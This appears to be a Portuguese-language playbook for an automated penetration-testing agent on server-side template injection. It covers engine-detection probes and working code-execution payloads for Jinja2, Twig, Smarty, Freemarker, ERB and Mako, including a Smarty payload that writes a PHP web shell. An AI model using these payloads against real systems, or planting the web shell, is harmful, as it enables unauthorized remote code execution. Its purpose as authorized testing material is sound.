---
title: RCE — Server-Side Template Injection (SSTI)
tags: [rce, ssti, template, jinja2, twig, handlebars, smarty, freemarker, erb, mako, velocity]
upstream: hexbrainai.com (HackerOne #423541 Shopify/Handlebars, #125980 Uber/Jinja2, #164224 Unikrn/Smarty)
---

# RCE — Server-Side Template Injection (SSTI)

> Quando o input do usuário é **concatenado no template** (e não passado como
> variável), a engine avalia suas expressões. A prova é a **avaliação aritmética**
> (`7*7 → 49`) e, depois, o acesso a objetos que leva a comando.

## Quando usar

- Campos que geram **e-mail, PDF, relatório, wiki, snippet, notificação,
  template de workflow**.
- O valor aparece "renderizado" (não literal) na saída.
- Você vê sintaxe de template no tráfego: `{{ }}`, `${ }`, `<%= %>`, `{% %}`,
  `#{ }`.

## 1. Detecção: sondas aritméticas por engine

Envie as três e compare a saída — só a engine correta avalia:

```
${7*7}      → 49   (Freemarker, Velocity/Java-ish, Mako ${})
{{7*7}}     → 49   (Jinja2, Twig, Nunjucks, Handlebars não avalia por padrão)
<%= 7*7 %>  → 49   (ERB, EJS)
#{7*7}      → 49   (Ruby string interpolation, se avaliado)
{7*7}       → 49   (Smarty legado)
```

Caso real (Uber #125980): `uber.com` RCE por **Flask/Jinja2** template injection.
Caso Shopify #423541: `Return Magic` e-mail templates com **Handlebars**;
`{{this.__proto__.constructor.name}}` → `Object` confirmou execução de expressão.

## 2. Confirmar a engine

| Resposta a `{{7*7}}` | Engine provável |
|---|---|
| `49` | Jinja2 / Twig / Nunjucks |
| `{{7*7}}` literal | Handlebars (não avalia) — tente `{{this}}` |
| erro `jinja2.exceptions` | Jinja2 |
| erro `Twig\Error` | Twig |
| `49` só em `${7*7}` | Freemarker / Mako |

Em Handlebars, a confirmação é **acessar propriedade**:
`{{this}}` → `[Object Object]`, `{{this.__proto__.constructor.name}}` → `Object`.

## 3. Escalar para RCE por engine

**Jinja2** (Flask):

```
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}   # achar subclasse com os
```

**Twig** (Symfony, versões com `filter`):

```
{{ ['id'] | filter('system') }}
{{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('id') }}
```

**Smarty** (Unikrn #164224):

```
{php}echo `id`;{/php}
{system('id')}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['c']); ?>",self::clearConfig())}
```

**Freemarker**:

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

**ERB** (Ruby):

```
<%= system('id') %>
<%= `id` %>
```

**Mako** (Python):

```
${__import__('os').popen('id').read()}
```

**Velocity** (Java):

```
#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))...
```

## 4. Confirmar com `id` (não com reverse shell)

Assim que tiver RCE de template, prove com `id`/`whoami`:

```
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

A saída de `id` no corpo é a prova. Reverse shell é desnecessária e instável.

## 5. SSTI × XSS × polyglot

- `{{7*7}}` ecoado **literal** = não é SSTI (talvez XSS de texto).
- `49` na saída = avaliação server-side (SSTI).
- Em contexto HTML, o mesmo `{{ }}` pode ser só client-side (Angular/Vue) → não
  é SSTI server-side; confirme pelo cálculo refletido **sem** JS.

## Evidência mínima (`record_finding`)

- `endpoint` + `field` (template/campo) + payload.
- `evidence`: a sonda `{{7*7}}` retornando `49` **e** a saída de `id` via SSTI.
- `control_evidence`: o mesmo campo com texto benigno (renderizado como texto) e
  a sonda com engine errada (`${7*7}` em Jinja não avalia).
- `engine`: qual engine e a versão, se visível.

## Cobertura (`record_coverage`)

- `sondas` — quais expressões avaliaram (`${}`, `{{}}`, `<%=%>`)?
- `engine` — identificada?
- `rce` — payload de comando executou (`id`)?
- `contexto` — usuário/host.

## Falsos positivos e kill signals

- `{{7*7}}` aparece **literal** → template não avalia (ou escapou).
- `49` vem de **JS do cliente** (Angular/Vue) → não é SSTI server-side.
- Engine em modo **sandbox** (Jinja `SandboxedEnvironment`, Twig `sandbox`)
  bloqueia `__globals__`/`system` → impacto limitado.
- Expressão avaliada mas sem acesso a `os`/`Runtime` → sem RCE (talvez info leak).

## Orçamento e parada

- 3 sondas aritméticas decidem a engine; não chute payloads de comando antes.
- Confirme `7*7` antes de tentar `os.popen`; economiza requisições.
- Se houver sandbox, registre a limitação e busque escape específico da versão.
